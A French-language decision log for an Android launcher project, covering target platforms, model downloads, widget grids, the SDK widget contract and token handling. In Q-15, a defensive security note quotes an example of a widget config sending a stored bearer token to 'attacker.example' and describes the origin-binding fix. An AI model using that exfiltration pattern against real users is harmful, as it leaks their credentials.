# Questions ouvertes et désaccords

Format : `Q-xx`, date, question, options, décision (quand elle est prise).

## Q-01 — Quelle cible pour la version Linux ? (2026-11-30, ouverte)
Timothe : « Android en premier, puis une distro Linux ». Le code actuel est 100 % Android (Compose Android, Room, AppWidgetHost, DreamService), rien n'est réutilisable tel quel sur un bureau Linux. La bibliothèque du projet contient des docs « Desktop v1.0 » (vision, specs, architecture, roadmap) qui ne sont pas dans le dépôt.
À trancher avant le jalon Linux : quelle distribution et quel environnement (GNOME, KDE, Wayland), quelle techno (Compose Multiplatform pour partager du Kotlin, ou autre), et les docs Desktop font-elles foi ?

## Q-02 — `.orchestrator.yaml` (2026-11-30, ouverte)
Fichier non suivi à la racine : config d'un outil de routage d'agents IA (planner / coder / migrator / reviewer / quick), qui complète un `~/.orchestrator/default.yaml` absent de la machine. Les dossiers `.orchestrator/noxus` et `.orchestrator/sessions` sont vides. Rien dans le build ne s'en sert.
Options : l'ajouter au `.gitignore` (proposé), le versionner, le supprimer. En attendant, on n'y touche pas.

## Q-03 — Tags `v0.1` et `v0.2` non poussés (2026-11-30, ouverte)
Les tags existent en local mais pas sur GitHub. Timothe pose les tags : à pousser par lui s'il le souhaite (`git push origin v0.1 v0.2`).

## Q-04 — Quel modèle MiDaS télécharger, et quand ? (2026-11-30, tranchée)
La spec (02, §4.1) annonce « MiDaS v2.1 Small (~30 MB) ». Le seul export TFLite officiel trouvé est `model_opt.tflite` de la release `v2_1` de isl-org/MiDaS (licence MIT) : **66 338 288 octets**, sans empreinte SHA-256 publiée. L'URL du code d'origine (`storage.googleapis.com/phasma-models/…`) n'existe pas.
Choix provisoire (réversible) : télécharger depuis la release GitHub officielle, en vérifiant la taille. Options : (a) garder ce fichier et figer son SHA-256 après un premier téléchargement vérifié par Timothe ; (b) héberger soi-même un modèle plus léger (quantifié ~16–30 Mo) ; (c) autre source.
Second point : le téléchargement (66 Mo) n'est lancé que par une action explicite (menu de l'appui long, taille affichée), jamais automatiquement. L'onboarding complet reste en v0.7 (T-63). Pas encore d'avertissement spécifique hors Wi-Fi.
Décision (Timothe, 2026-11-30, dans le fil du projet) : « continue avec le model de 66Mo » — option (a). SHA-256 calculé le même jour sur l'asset de la release (taille 66 338 288 octets conforme) et vérifié à chaque téléchargement : `93d871071edff1218973ce25ee27ce95ccd20450c70a55e1b89efa3f5a772cdd`.

## Q-05 — Benchmark GPU et inpainting LaMa (2026-11-30, ouverte)
La spec prévoit un benchmark GPU « rendu 256×256 » (T-23) qui choisit entre LaMa pleine résolution, LaMa basse résolution et un flou de bords (T-26). Deux points ne sont pas définis :
1. **Que mesurer ?** Proposition : la durée réelle de la première inférence MiDaS 256×256 (même pile TFLite/GPU que LaMa), enregistrée comme score, au lieu d'un rendu synthétique.
2. **Quel modèle LaMa ?** Il n'existe pas d'export TFLite officiel ; les conversions communautaires font ~50–200 Mo, à télécharger en plus de MiDaS.
En attendant : remplissage rapide sans modèle (`EdgeFill`, plus proche couleur + flou) pour tous les niveaux. Le rendu est correct pour de petits décalages (±20 dp) ; LaMa ne vaudrait le coût que si la recette R-10 montre des artefacts gênants.

## Q-06 — Identifiant de page pour les widgets (2026-11-30, ouverte)
`WidgetEntity.pageId` est une chaîne, mais les pages de l'accueil n'ont pas encore d'identité (seulement un index de `HorizontalPager`, 3 pages fixes). Choix provisoire (réversible, sans changer le schéma) : `pageId = "home:<index>"` (`SystemWidgetPlacement.pageIdFor`). Quand les pages des Default States auront un id (v0.5, `NavigationEngine`), il faudra migrer ces valeurs. Par ailleurs l'entité n'a pas de champ « ordre » : l'empilement utilise `y` (en lignes de grille).

## Q-07 — Identifiant de page des widgets importés (2026-11-30, fusionnée dans Q-06)
L'import JSON utilise la même convention que les widgets Android (`SystemWidgetPlacement.pageIdFor`, `home:<index>`).

## Q-08 — Où vivent les fichiers `.json` des widgets ? (2026-11-30, ouverte)
`WidgetEntity.jsonConfigPath` n'a pas de convention : l'import (T-37) n'existe pas encore. Choix provisoire (réversible) du polling (T-38) : chemin absolu lu tel quel, chemin relatif résolu depuis `context.filesDir` (`widgets/WidgetConfigReader.kt` `FileWidgetConfigReader`). Proposé pour T-37 : copier le fichier importé dans `filesDir/widgets/<id>.json` et stocker le chemin relatif `widgets/<id>.json`.

## Q-09 — `launcher` peut-il dépendre de `widgets` ? (2026-11-30, tranchée par défaut)
CodeRabbit signalait que `HomeScreen` importe `widgets`, contraire au graphe historique (`launcher` ne dépendant que de `core`). Ce graphe interdisait déjà l'usage de `wallpaper` par `HomeScreen`. Option A proposée à Timothe le 2026-11-30, appliquée faute d'avis contraire : `launcher` devient la couche du dessus (racine de composition), aucune fonctionnalité ne l'importe ; option B (couche « app » supplémentaire) écartée. Règle dans `docs/ARCHITECTURE.md` (« Layering rule »), vérifiée par `CoreLayeringTest` et `LauncherLayeringTest`.

## Q-10 — Comment widgets et icônes cohabitent sur une page ? (2026-11-30, revu le 2026-12-01 après recette de la v0.4)
**Décision de Timothe (recette v0.4) : une seule grille.** La règle « widgets en haut, au plus la moitié de l'écran / apps en bas » est abandonnée : les widgets restaient bloqués dans la moitié haute.
Choix fait (réversible) : chaque page d'accueil a une grille unique de 4 colonnes sur toute la page sauf le dock, partagée par les widgets (Android et JSON) et les apps épinglées ; une cellule n'est prise que par un élément (`WidgetGrid.resolveHome`, vérifié par chaque écriture sous `WidgetPlacementLock`, que prennent aussi les apps). Lignes d'au moins 80 dp, nombre déduit de la hauteur de l'écran moins 32 dp (barre d'état) et 120 dp (indicateur et dock) (`WidgetGrid.sizeFor`, 8 lignes sur 800 dp) ; les cellules s'étirent pour remplir la page mesurée. Le nombre de lignes vient de l'écran, pas de la page mesurée, pour que l'ajout d'un élément (sans mise en page sous la main) et l'affichage utilisent la même grille.
Ordre de résolution d'une page : positions valides des widgets, puis des apps, puis les éléments mal placés vont dans la première zone libre de leur taille (widgets d'abord), sinon « hors de la grille » (liste avec Retirer, et Déplacer vers une page pour une app).
Migration 3 → 4 (sans perte) : chaque app descend du nombre de lignes qu'occupaient les widgets de sa page (la zone des widgets était haute jusqu'au widget le plus bas). Sur un écran court, une page pleine peut ne plus tout contenir : les apps en trop sont affichées ailleurs ou listées « hors de la grille », rien n'est supprimé.
Écartés : des widgets qui poussent les icônes (réorganisation automatique), des widgets superposés aux icônes.

## Q-11 — Contrat des widgets SDK et confiance des signatures (2026-11-30, ouverte)
Les specs ne disent que « bindService vers un APK SDK, vérification de signature » (03, `WidgetSdkBridge`). T-39 a fait des choix provisoires (réversibles, rien n'est encore utilisé par un écran) :
1. **Contrat** : `Messenger` plutôt qu'AIDL (pas de fichier d'interface partagé, versionnable par clés de Bundle). Action `com.phasma.launcher.sdk.action.BIND_WIDGET`, messages `MSG_RENDER` → `MSG_RENDER_RESULT` (`RemoteViews` ou Bundle de champs) / `MSG_ERROR`. Détail : `docs/SDK_WIDGETS.md`. Options : garder ; passer en AIDL ; ajouter d'autres messages (abonnement, mises à jour poussées).
2. **Rotation de clé** : un APK dont la clé actuelle n'est pas autorisée est accepté si une clé plus ancienne de sa lignée de rotation (vérifiée par Android) l'est. Options : garder (proposé) ; exiger la clé actuelle ; accepter puis ajouter automatiquement la nouvelle clé.
3. **Autoriser une signature** : pas d'interface. Proposé : dans le menu de l'appui long, « Ajouter un widget SDK… » liste les paquets qui déclarent l'action, affiche l'empreinte SHA-256 et demande « Faire confiance » avant tout bind.

## Q-12 — Quand retirer `security-crypto` ? (2026-11-30, ouverte)
T-34 remplace EncryptedSharedPreferences par `SecretStore` (Keystore AES-GCM). La dépendance reste pour `LegacyTokenMigration`, qui relit l'ancien fichier `phasma_secure_tokens` au premier démarrage après mise à jour. Choix provisoire : la garder tant qu'un téléphone peut encore avoir l'ancien fichier. Proposé : la retirer (avec `LegacyTokenMigration`) une version après la v0.4, une fois la recette R-17 validée sur le téléphone de Timothe ; un téléphone qui saute cette version devra ressaisir ses tokens.

## Q-13 — Pages d'accueil personnalisables : choix de T-69 (2026-12-01, choix provisoires)
Décision de Timothe (2026-12-01) : pages d'accueil personnalisables plus une page « Toutes les apps ». Choix faits pendant la réalisation, tous réversibles :
1. **Premier lancement** : rien n'est épinglé d'office. Chaque page d'accueil sans app affiche « Cette page est vide. Appui long sur une app du tiroir > « Ajouter à l'accueil ». Toutes vos apps sont sur la dernière page. » Option écartée : épingler les 20 premières apps sur la page 1.
2. **Grille des apps** : 4 × 5 cellules fixes par page (`HomeAppGrid.GRID`, la « grille 4×5 » de T-04), sous la zone des widgets (Q-10). Widgets et apps ont deux grilles séparées : ils ne peuvent pas prendre la même cellule, et la base refuse deux apps dans une cellule (index unique). Si l'écran est trop court (zone des widgets haute), la grille d'apps défile. Écarté : une grille unique où widgets et icônes se repoussent. **Remplacé le 2026-12-01** par la grille commune de Q-10 (plus de grille 4 × 5 fixe ni de défilement).
3. **Page des apps épinglées** : stockée comme un index entier (`home_apps.page`), alors que les widgets utilisent `"home:<index>"` (Q-06). Les deux devront migrer ensemble vers les ids de pages de v0.5.
4. **Ajout** : première cellule libre de la page courante, puis des pages suivantes, puis retour aux premières ; depuis la page « Toutes les apps », on commence à la page 1. Toast si tout est plein.
5. **Changer de page** : pas de glisser au bord de l'écran (le geste appartient à la page qui défile) ; à la place, « Déplacer vers la page N » dans le menu de l'app et en action TalkBack. Une même app peut être épinglée plusieurs fois.
6. **Réduire le nombre de pages** : les apps des pages retirées vont dans les cellules libres des pages restantes, en partant de la dernière ; refus avec explication si elles ne tiennent pas, ou si une page retirée contient encore des widgets (les widgets ne sont pas déplacés).
7. **Nettoyage** : une app épinglée dont l'activité de lancement n'existe plus est supprimée à chaque nouvelle liste d'apps (démarrage, puis `PACKAGE_ADDED` / `PACKAGE_REMOVED` hors mise à jour / `PACKAGE_CHANGED`). Une liste vide est ignorée (requête ratée). Depuis la revue de #36 : une app seulement désactivée (activité encore connue de PackageManager, `AppRepository.componentExists`) garde sa place, cachée, et revient quand elle est réactivée.
8. **Dock** : inchangé (5 premières apps alphabétiques), indépendant des pages.

## Q-14 — Tri intelligent des apps (T-70) (2026-12-01, ouverte)
Idée de Timothe : regrouper les apps en catégories pour les retrouver, « un truc d'IA », corrigeable, qui apprend des corrections.
Proposition par étapes, tout sur l'appareil (aucune donnée envoyée) :
1. Base : `ApplicationInfo.category` (Android 8+, renseignée par le développeur : jeux, audio, vidéo, image, social, actualités, cartes, productivité…) + règles sur le nom de paquet.
2. Correction : l'utilisateur change la catégorie d'une app ; la correction est mémorisée et prioritaire.
3. Apprentissage : un petit classifieur local (ex. naïf bayésien sur les mots du nom, du paquet et de la catégorie Android) réentraîné avec les corrections, pour classer les nouvelles apps.
À trancher : liste des catégories (fixe ou personnalisable), où les afficher (dossiers dans le tiroir, onglets, page dédiée), et à quel jalon.

## Q-15 — À quelles origines un token peut-il être envoyé ? (2026-12-01, choix provisoire)
Remarque CodeRabbit sur la PR #36 (CWE-441) : un fichier importé pouvait envoyer un token déjà enregistré vers l'URL de son choix (`Authorization: Bearer {{API_KEY}}` vers `https://attacker.example`). Choix fait (réversible) :
1. **Liaison** : chaque token est lié à des origines `schéma://hôte:port` (`widgets/TokenOrigins.kt`), stockées chiffrées à côté du token dans `SecretStore` (entrée `<CLÉ>@origins`, nom impossible pour un token `\w+`). `TokenRepository.isAllowed` / `resolveTokensFor`.
2. **Origine d'un widget** : lue dans `api.url` telle qu'écrite. Un `{{KEY}}` dans le schéma, l'hôte ou le port est refusé à l'import et au rafraîchissement (sinon l'origine dépendrait d'une valeur secrète). Les tokens restent permis dans le chemin, la requête et les en-têtes. Toute URL avec userinfo (`@` avant l'hôte, brut ou `%40`, même vide) est refusée (CWE-346, revue de #37), et le fetcher recalcule l'origine sur l'URL réellement résolue juste avant l'envoi (`TokenOrigins.ofResolved`) : elle doit être celle à laquelle les tokens sont liés.
3. **Import** : un token saisi est lié à l'origine du widget. Un token déjà enregistré mais lié à d'autres origines demande une confirmation explicite (« Le widget X veut utiliser le token CLÉ vers hôte Y », bouton « Autoriser et importer ») ; sans accord, rien n'est créé ni lié. Un token enregistré sans aucune origine est redemandé.
4. **Rafraîchissement** : `WidgetDataFetcher` refuse avant tout appel si un token n'est pas lié à l'origine (requête initiale comprise) ; les redirections restaient déjà limitées à la même origine.
5. **Migration douce** (`TokenOriginMigration`, une fois par processus, avant un import et avant un tour de polling) : un token sans origine est lié à l'origine du premier widget enregistré (ordre de la table) qui l'utilise ; sinon il reste non lié, n'est jamais envoyé et sera redemandé.
Limites : `webSocketUrl` n'est pas encore utilisé ; ses tokens sont liés à l'origine de `api.url`, et le futur client WebSocket devra appliquer la même règle. Pas encore d'écran pour voir ou retirer les origines d'un token.
Options : garder (proposé) ; autoriser une liste d'origines déclarée dans le fichier (toujours confirmée) ; lier par hôte seulement (sans port).

## Q-22 — Redimensionner par le coin, barre d'icônes des apps (2026-12-01, choix provisoires)
Retours de Timothe après recette de la v0.4 : redimensionner par une poignée de coin, sans liste de tailles ; appui long sur une app : boutons horizontaux en icônes seules. Choix faits pendant la réalisation (`fix/v04-grille-unifiee`), tous réversibles :
1. **Entrer dans le redimensionnement** : un widget sélectionné (appui long) montre aussitôt la poignée en bas à droite ; une app montre d'abord sa barre d'icônes, et « Redimensionner » fait apparaître la poignée. Le coin haut gauche ne bouge pas ; pendant le glisser, un contour montre la taille visée (rouge si elle chevauche un autre élément) ; au relâcher, la taille est gardée si elle tient, sinon l'élément revient. La liste « Redimensionner » de la barre des widgets est retirée.
2. **Aimantation d'un widget Android** : la taille suit les cellules et ne descend jamais sous la plus petite taille acceptée (`minResizeWidth` / `minResizeHeight` sur un axe que `resizeMode` laisse changer, `minWidth` / `minHeight` sinon). Jusqu'à la plus grande taille acceptée (`maxResizeWidth` / `maxResizeHeight`, Android 12+, sur un axe redimensionnable ; sur un axe fixe, la zone reçue à l'ajout), le widget est mis en page à sa taille réelle. Au-delà, il est mis en page à la plus grande taille acceptée qui garde les proportions de la zone, puis dessiné plus grand (`WidgetSizing.renderFor`). Sans maximum déclaré (avant Android 12), il n'est jamais agrandi par mise à l'échelle.
3. **Taille transmise** : la taille de mise en page (pas la taille agrandie) est envoyée au fournisseur par `AppWidgetHostView.updateAppWidgetSize` (liste de `SizeF` à partir d'Android 12, min / max avant), à chaque changement.
4. **Carte JSON** : la carte remplit sa zone ; son contenu est agrandi ou réduit proportionnellement, avec le facteur 1 à sa taille d'import (au moins 2 colonnes, hauteur selon ses champs), entre 0,25 et 4 (`WidgetSizing.jsonCardScale`).
5. **App** : toujours un carré (1 × 1, 2 × 2, …) ; l'icône et le nom sont agrandis du même facteur. Stocké dans `home_apps.spanX` / `spanY` (migration 3 → 4).
6. **Barre de l'app** : déplacer, redimensionner, retirer, infos de l'app, désinstaller, en icônes avec une description TalkBack chacune, dans une fenêtre qui ne prend pas le focus (le glisser continue après l'appui long). « Déplacer » : l'app suit le doigt dès qu'on la touche, et des flèches l'envoient à la page précédente ou suivante qui a de la place (remplace « Déplacer vers la page N » du menu, qui reste en action TalkBack). Un tap sur une zone vide termine la sélection.
7. **TalkBack** : « Agrandir » et « Réduire » (une cellule de plus ou de moins dans les deux sens, sinon dans un seul ; une de plus pour une app) sur chaque widget, chaque app et la poignée.
Options : garder ; poignée sur les quatre coins ; mode édition global (autre lot) qui montre toutes les poignées ; apps rectangulaires.

## Q-24 — Quand faire l'éditeur simple de widgets (T-75) ? (2026-12-01, tranchée)
Proposé à Timothe : un éditeur visuel simple juste après v0.5 (choisir une API, cliquer les champs, les placer), le Widget DSL complet restant en Widgets+. Décision (Timothe, 2026-12-01) : oui, juste après v0.5.
